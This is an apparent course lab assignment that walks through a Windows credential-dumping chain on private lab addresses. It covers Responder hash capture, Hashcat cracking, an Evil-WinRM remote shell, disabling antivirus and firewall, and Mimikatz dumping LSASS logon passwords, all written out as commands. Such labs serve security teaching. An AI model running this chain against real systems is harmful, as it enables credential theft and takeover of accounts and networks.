# Credential Dumping with Mimikatz (Assignment 7)

**Lab Setup (Domain: `name.com` | Same Adapter | All VMs pingable)**
- **DC (Windows Server):** `192.168.1.1/24` *(or `192.168.10.1`)*
- **Target Client (Windows 10):** `192.168.1.2/24` *(or `192.168.10.2`)*
- **Attacker (Kali Linux):** `192.168.1.3/24` *(or `192.168.10.3`)*

**Exam Key Points:** **Credential Dumping** extracts credentials (NTLM hashes, tickets, plaintext passwords) from Windows memory (**LSASS**) using **Mimikatz**. Chain: Capture Net-NTLMv2 hash via **Responder** > Crack offline with **Hashcat** (`-m 5600`) > Remote shell via **Evil-WinRM** > Dump memory creds with **Mimikatz** (`privilege::debug` > `sekurlsa::logonpasswords`).

## 1. Capture NTLMv2 Hash (Kali & Win 10)
```
- **Kali:** `sudo apt update` > New Tab > `sudo responder -I eth0 -dwr`
- **Win 10:** `Win + R` > Enter non-existent path (e.g., `\\fakefile`) > Network error triggers hash
```

## 2. Save & Crack Hash (Kali)
```
Copy captured hash from Responder > `nano hash.txt` > Paste > `Ctrl + X` > `Y` > `Enter` > `nano password.txt` > Add random passwords + `pass@word1` > Save > Verify: `cat hash.txt` & `cat password.txt` > `hashcat -m 5600 hash.txt password.txt --force` > Cracks `pass@word1`
```
## 3. Enable WinRM & Get Remote Shell
```
- **Win 10 (Admin PowerShell):** `winrm quickconfig` > Confirm `y`
- **Kali:** `sudo su` > `evil-winrm -i 192.168.1.2 -u 'NAME\Administrator' -p 'pass@word1'` > Drops into `PS C:\>`
```
## 4. Stage Mimikatz
```
Disable Firewall & Antivirus on Win 10 > Download Mimikatz ZIP (GitHub / ParrotSec mirror) > Copy ZIP to Win 10 & Kali > Extract ZIP
```
## 5. Dump Credentials (Win 10 Admin / Evil-WinRM Shell)
```
Open extracted folder > `x64` > Run `mimikatz.exe` *(or execute via Kali `evil-winrm` shell if no direct GUI access)* > `privilege::debug` *(verify `Privilege '20' OK`)* > `sekurlsa::logonpasswords` > View dumped credentials & hashes
```
